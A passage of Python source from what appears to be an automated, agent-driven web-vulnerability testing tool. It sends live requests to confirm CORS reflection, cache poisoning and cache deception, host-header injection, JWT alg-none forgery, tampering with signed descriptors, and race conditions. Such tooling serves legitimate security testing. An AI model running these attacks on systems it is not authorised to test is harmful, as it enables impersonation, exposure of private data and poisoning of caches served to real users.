        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs)
    res = []
    for leg, o in ((l, origin), (ln, "null")):
        acao = fingerprint.hdr(leg["headers"], "access-control-allow-origin")
        acac = (fingerprint.hdr(leg["headers"], "access-control-allow-credentials") or "").lower() == "true"
        res.append({"origin": o, "acao": acao, "credentials": acac})
    marker = p.get("marker")
    exploitable = [r for r in res if r["acao"] == r["origin"] and r["credentials"]]
    meas = {"results": res}
    if exploitable and marker and fingerprint.contains(l["_text"], marker) and p.get("session"):
        return _finish(eng, ctx, "CONFIRMED", "credentialed-reflection-with-data",
                       f"arbitrary origin {exploitable[0]['origin']} is reflected with credentials and the "
                       f"credentialed response carries {marker!r}. Ship a working PoC page.", legs, meas)
    if exploitable:
        return _finish(eng, ctx, "MAPPED", "reflection-without-demonstrated-impact",
                       "origin reflected with credentials, but no sensitive marker demonstrated - triagers close "
                       "this as informative (noise class permissive-cors-no-impact)", legs, meas)
    return _finish(eng, ctx, "DISPROVEN", "not-reflected", "arbitrary/null origin not trusted with credentials", legs, meas)


# ------------------------------------------------------------------ cache poisoning / deception
def cache_poison(eng: Eng, p: dict) -> dict:
    ctx = _ctx("cache-poison", p)
    ctx["bug_class"] = p.get("bug_class") or "cache-poisoning"
    header = p.get("header", "X-Forwarded-Host")
    canary = f"m0n{secrets.token_hex(3)}.example"
    cb = "m0ncb" + secrets.token_hex(3)
    sep = "&" if "?" in p["url"] else "?"
    url = f"{p['url']}{sep}{cb}=1"
    poison = _leg(eng, "poison", _spec(p, url=url, headers=_hdrs(p.get("headers")) + [(header, canary)]), ctx)
    time.sleep(float(p.get("settle", 1.0)))
    clean = _leg(eng, "clean", _spec(p, url=url, session=None), ctx)
    legs = [poison, clean]
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs)
    def cached(leg):
        hs = {k.lower(): v for k, v in leg["headers"]}
        return {k: hs.get(k) for k in ("x-cache", "cf-cache-status", "age", "x-cache-hits", "x-vercel-cache") if hs.get(k)}
    reflected = canary in poison["_text"] or any(canary in v for _, v in poison["headers"])
    meas = {"header": header, "canary": canary, "buster": cb, "poison_cache": cached(poison), "clean_cache": cached(clean)}
    if not reflected:
        return _finish(eng, ctx, "DISPROVEN", "not-reflected", f"{header} canary not reflected", legs, meas)
    if canary in clean["_text"] or any(canary in v for _, v in clean["headers"]):
        return _finish(eng, ctx, "CONFIRMED", "served-from-cache",
                       f"a clean request (no {header}) with the same cache key received the canary - the cache "
                       "was poisoned (a unique cache-buster kept real users unaffected)", legs, meas)
    return _finish(eng, ctx, "MAPPED", "reflected-not-cached",
                   f"{header} is reflected (unkeyed input?) but the clean request was not served the canary", legs, meas)


def cache_deception(eng: Eng, p: dict) -> dict:
    ctx = _ctx("cache-deception", p)
    ctx["bug_class"] = p.get("bug_class") or "cache-deception"
    marker = p.get("marker")
    if not marker or not p.get("session"):
        raise ValueError("cache-deception needs --as <session> and --marker <private value>")
    legs = []
    for suf in p.get("suffixes") or [f"/m0n{secrets.token_hex(2)}.css", f";m0n{secrets.token_hex(2)}.css",
                                     f"%2fm0n{secrets.token_hex(2)}.css", f"/.m0n{secrets.token_hex(2)}.js"]:
        url = p["url"].rstrip("/") + suf
        authed = _leg(eng, f"authed {suf}", _spec(p, url=url), ctx)
        legs.append(authed)
        if not fingerprint.contains(authed["_text"], marker):
            continue
        time.sleep(float(p.get("settle", 1.0)))
        anon = _leg(eng, f"anonymous {suf}", _spec(p, url=url, session=None, headers=[]), ctx)
        legs.append(anon)
        if fingerprint.contains(anon["_text"], marker):
            return _finish(eng, ctx, "CONFIRMED", "private-data-cached",
                           f"private marker {marker!r} served to an anonymous request at {url}", legs)
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs)
    return _finish(eng, ctx, "DISPROVEN", "not-cached", "no suffix both served the private page and cached it", legs)


def host_header(eng: Eng, p: dict) -> dict:
    ctx = _ctx("host-header", p)
    ctx["bug_class"] = p.get("bug_class") or "host-header"
    canary = f"m0n{secrets.token_hex(3)}.example"
    legs, hits = [], []
    for h in p.get("headers_to_try") or ["X-Forwarded-Host", "X-Host", "X-Forwarded-Server", "Forwarded"]:
        val = f"host={canary}" if h == "Forwarded" else canary
        l = _leg(eng, h, _spec(p, headers=_hdrs(p.get("headers")) + [(h, val)]), ctx)
        legs.append(l)
        if canary in l["_text"] or any(canary in v for _, v in l["headers"]):
            hits.append(h)
    if hits:
        return _finish(eng, ctx, "MAPPED", "reflected", f"canary reflected via {', '.join(hits)}; prove impact "
                       "(password-reset link to your OOB host, cache poisoning) before reporting", legs,
                       {"canary": canary, "reflected_via": hits})
    return _finish(eng, ctx, "DISPROVEN", "not-reflected", "no forwarded-host variant reflected", legs)


# ------------------------------------------------------------------ descriptors & jwt
def _b64url_dec(s: str) -> bytes:
    import base64
    s2 = s + "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s2)


def _b64url_enc(b: bytes) -> str:
    import base64
    return base64.urlsafe_b64encode(b).decode().rstrip("=")


def decode_descriptor(value: str) -> dict:
    out: dict = {"raw": value[:300]}
    v = value.strip()
    if v.count(".") == 2 and v.startswith("eyJ"):
        h, pl, sig = v.split(".")
        try:
            out.update({"format": "jwt", "header": json.loads(_b64url_dec(h)), "payload": json.loads(_b64url_dec(pl)),
                        "signature_present": bool(sig)})
        except Exception as e:
            out["error"] = f"jwt decode failed: {e}"
        return out
    for dec in (lambda s: _b64url_dec(s), lambda s: __import__("base64").b64decode(s + "=" * (-len(s) % 4))):
        try:
            raw = dec(v)
            txt = raw.decode("utf-8")
            try:
                obj = json.loads(txt)
                out.update({"format": "base64-json", "decoded": obj})
                keys = {k.lower() for k in obj} if isinstance(obj, dict) else set()
                out["signature_fields"] = sorted(k for k in keys if k in ("sig", "signature", "mac", "hmac", "hash", "digest", "token"))
            except ValueError:
                out.update({"format": "base64-text", "decoded": txt[:500]})
            return out
        except Exception:
            continue
    if v.startswith("/wE") or v.startswith("dDw"):
        out["format"] = "aspnet-viewstate"
        out["note"] = ("ViewState: a corrupted graph fails like a MAC rejection; disturb only the trailing region "
                       "(~20 bytes HMACSHA1 / ~32 bytes HMACSHA256) and parse the graph before concluding")
        return out
    out["format"] = "opaque"
    return out


def descriptor(eng: Eng, p: dict) -> dict:
    """The One Question: decode it, is it signed, is the signature CHECKED?"""
    ctx = _ctx("descriptor", p)
    ctx["bug_class"] = p.get("bug_class") or "unsigned-descriptor"
    prm, orig = p["param"], p["value"]
    info = decode_descriptor(orig)
    tampered = p.get("tampered")
    if not tampered:
        if info.get("format") == "base64-json" and isinstance(info.get("decoded"), dict) and p.get("set"):
            obj = dict(info["decoded"])
            for kv in p["set"]:
                k, v = kv.split("=", 1)
                obj[k] = json.loads(v) if v[:1] in "[{\"0123456789tfn" and v not in ("t", "f", "n") else v
            tampered = _b64url_enc(json.dumps(obj, separators=(",", ":")).encode())
        else:
            raise ValueError("descriptor needs --tampered <value> or --set key=value for base64-json blobs")
    up, bp = set_param(p["url"], p.get("body"), prm, orig, "replace")
    un, bn = set_param(p["url"], p.get("body"), prm, orig[:-4] + "AAAA" if len(orig) > 8 else "AAAA", "replace")
    ut, bt = set_param(p["url"], p.get("body"), prm, tampered, "replace")
    q = dict(p)
    q.update({"positive": _spec(p, url=up, body=bp), "negative": _spec(p, url=un, body=bn),
              "test": _spec(p, url=ut, body=bt), "bug_class": ctx["bug_class"]})
    if p.get("pos_marker") and p.get("prot_marker"):
        v = triad(eng, q)
        v.setdefault("measurements", {})["descriptor"] = info
        return v
    legs = [_leg(eng, "original", q["positive"], ctx), _leg(eng, "corrupted", q["negative"], ctx),
            _leg(eng, "tampered", q["test"], ctx)]
    meas = {"descriptor": info}
    if legs[2]["fp"] == legs[1]["fp"]:
        return _finish(eng, ctx, "DISPROVEN", "tamper-rejected", "tampered value is treated like a corrupted one "
                       "(consistent with verification - not proof of it)", legs, meas)
    return _finish(eng, ctx, "UNRESOLVED", "accepted-not-proven",
                   "tampered value was not refused, but acceptance is not a finding: rerun with --pos-marker/"
                   "--prot-marker and show the tampered descriptor returning the other object", legs, meas)


def jwt(eng: Eng, p: dict) -> dict:
    ctx = _ctx("jwt", p)
    ctx["bug_class"] = p.get("bug_class") or "jwt"
    tok = p.get("token")
    if not tok and p.get("token_session"):
        from . import vault as _vault
        tok = _vault.jwt_of(eng, p["token_session"])
        if not tok:
            raise ValueError(f"vault session {p['token_session']!r} carries no JWT")
    if not tok:
        raise ValueError("jwt needs -p token_session=<vault name> (preferred: the token never leaves the vault) "
                         "or -p token=<jwt>")
    parts = tok.split(".")
    if len(parts) != 3:
        raise ValueError("not a JWS compact token")
    header = json.loads(_b64url_dec(parts[0]))
    payload = json.loads(_b64url_dec(parts[1]))
    claims = dict(payload)
    for kv in p.get("set") or []:
        k, v = kv.split("=", 1)
        claims[k] = int(v) if v.isdigit() else v
    pl = _b64url_enc(json.dumps(claims, separators=(",", ":")).encode())
    variants = {
        "alg-none": _b64url_enc(json.dumps({**header, "alg": "none"}, separators=(",", ":")).encode()) + "." + pl + ".",
        "alg-None": _b64url_enc(json.dumps({**header, "alg": "None"}, separators=(",", ":")).encode()) + "." + pl + ".",
        "sig-stripped": parts[0] + "." + pl + ".",
        "sig-kept-claims-changed": parts[0] + "." + pl + "." + parts[2],
    }
    where = p.get("where", "header")
    def spec_for(t):
        if where == "header":
            return _spec(p, headers=[x for x in _hdrs(p.get("headers")) if x[0].lower() != "authorization"]
                         + [("Authorization", f"Bearer {t}")], session=None)
        return _spec(p, headers=[x for x in _hdrs(p.get("headers")) if x[0].lower() != "cookie"]
                     + [("Cookie", f"{where}={t}")], session=None)
    pos = _leg(eng, "original", spec_for(tok), ctx)
    neg = _leg(eng, "garbage", spec_for(parts[0] + "." + parts[1] + ".AAAA" + parts[2][4:]), ctx)
    legs = [pos, neg]
    accepted = []
    for name, t in variants.items():
        l = _leg(eng, name, spec_for(t), ctx)
        legs.append(l)
        if l["fp"] != neg["fp"] and l["status"] and l["status"] < 400:
            accepted.append(name)
            if p.get("prot_marker") and fingerprint.contains(l["_text"], p["prot_marker"]):
                return _finish(eng, ctx, "CONFIRMED", f"{name}-impersonation",
                               f"variant '{name}' with claims {p.get('set')} was accepted and returned the protected "
                               f"marker {p['prot_marker']!r}", legs, {"header": header, "accepted": accepted})
    meas = {"header": header, "claims": list(payload), "accepted": accepted}
    if p.get("pos_marker") and not fingerprint.contains(pos["_text"], p["pos_marker"]):
        return _finish(eng, ctx, "UNRESOLVED", "positive-control-failed", "original token did not return pos marker", legs, meas)
    if pos["fp"] == neg["fp"]:
        return _finish(eng, ctx, "UNRESOLVED", "controls-indistinguishable", "original and garbage tokens look the same", legs, meas)
    if accepted:
        return _finish(eng, ctx, "UNRESOLVED", "accepted-not-proven",
                       f"variants {accepted} were not refused; demonstrate impact with --set sub=<other> --prot-marker",
                       legs, meas)
    return _finish(eng, ctx, "DISPROVEN", "variants-rejected", "all forged variants behaved like the garbage token", legs, meas)


# ------------------------------------------------------------------ race & matrix
def race(eng: Eng, p: dict) -> dict:
    ctx = _ctx("race", p)
    ctx["bug_class"] = p.get("bug_class") or "race-condition"
    from . import race as racemod
    n = max(2, min(int(p.get("n", 10)), 30))
    res = racemod.burst(eng, p, n, ctx)
    legs = res["legs"]
    meas = {"n": n, "statuses": res["statuses"], "spread_ms": res["spread_ms"]}
    check = p.get("check")
    if not check:
        return _finish(eng, ctx, "MAPPED", "burst-only", "burst sent; supply -p check={url,session} plus "
                       "count_marker/count_regex and expect_max to judge an invariant", legs, meas)
    cl = _leg(eng, "read-back", check, ctx)
    legs.append(cl)
    count = len(re.findall(p.get("count_regex") or re.escape(p.get("count_marker", "")), cl["_text"])) \
        if (p.get("count_regex") or p.get("count_marker")) else None
    meas["observed"] = count
    if count is not None and count > int(p.get("expect_max", 1)):
        return _finish(eng, ctx, "CONFIRMED", "invariant-breached",
                       f"read-back shows {count} applications; the invariant allows at most {p.get('expect_max', 1)}",
                       legs, meas)
    if count is None:
        return _finish(eng, ctx, "UNRESOLVED", "no-measure", "no count rule supplied", legs, meas)
    return _finish(eng, ctx, "DISPROVEN", "invariant-held", f"read-back shows {count} (<= {p.get('expect_max', 1)})", legs, meas)


def matrix(eng: Eng, p: dict) -> dict:
    """XBOW-style baseline learning: what can each role see, before testing."""
    ctx = _ctx("matrix", p)
    sessions = p.get("sessions") or []
    urls = p.get("urls") or []
    legs, table = [], {}
    for u in urls[:40]:
        row = {}
        for s in ["__anon__"] + sessions:
            l = _leg(eng, f"{s} {u[:50]}", {"method": p.get("method", "GET"), "url": u,
                                            "session": None if s == "__anon__" else s}, ctx)
            legs.append(l)
            row[s] = {"status": l["status"], "len": l["len"], "fp": l["fp"], "op": l["op"]}
        fps = {}
        for s, c in row.items():
            fps.setdefault(c["fp"], []).append(s)
        row["_shared"] = [v for v in fps.values() if len(v) > 1 and c["status"] and c["status"] < 400]
        table[u] = row
    cands = [{"url": u, "same_response_for": r["_shared"]} for u, r in table.items() if r["_shared"]]
    return _finish(eng, ctx, "MAPPED", "access-matrix",
                   f"{len(urls)} urls x {len(sessions) + 1} identities recorded; {len(cands)} cells where different "
                   "identities got identical bodies (candidates for a triad, NOT findings)", legs,
                   {"table": table, "candidates": cands})


RUNNERS = {
    "triad": triad, "unauth": unauth, "param-read": param_read, "verbs": verbs, "sqli-bool": sqli_bool,
    "time": time_based, "xss-reflect": xss_reflect, "xss-browser": xss_browser, "ssti": ssti,
    "redirect": redirect, "ssrf-oob": ssrf_oob, "traversal": traversal, "cors": cors,
    "cache-poison": cache_poison, "cache-deception": cache_deception, "host-header": host_header,
    "descriptor": descriptor, "jwt": jwt, "race": race, "matrix": matrix,
}


def run(eng: Eng, kind: str, params: dict) -> dict:
    if kind not in RUNNERS:
        raise ValueError(f"unknown experiment {kind!r}. Kinds: {', '.join(RUNNERS)}")
    return RUNNERS[kind](eng, params)


def get_verdict(eng: Eng, vid: str) -> dict | None:
    return db.one(eng, "SELECT * FROM verdicts WHERE id=?", (vid,))


def list_verdicts(eng: Eng, kind: str = "", verdict: str = "", limit: int = 200) -> list[dict]:
    sql, args = ["SELECT id, ts, kind, bug_class, thesis, target, verdict, reason, reason_code, sealed, finding_id, "
                 "agent, model, round_id FROM verdicts WHERE 1=1"], []
    if kind:
        sql.append("AND kind=?")
        args.append(kind)
    if verdict:
        sql.append("AND verdict=?")
        args.append(verdict.upper())
    sql.append("ORDER BY ts DESC LIMIT ?")
    args.append(limit)
    return db.all_(eng, " ".join(sql), args)


def verdict_stats(eng: Eng) -> dict:
    rows = db.all_(eng, "SELECT verdict, COUNT(*) c FROM verdicts GROUP BY verdict")
    d = {r["verdict"]: r["c"] for r in rows}
    total = sum(d.get(k, 0) for k in ("CONFIRMED", "DISPROVEN", "UNRESOLVED"))
    d["total_judged"] = total
    d["confirm_rate"] = round(d.get("CONFIRMED", 0) / total, 4) if total else 0
    return d
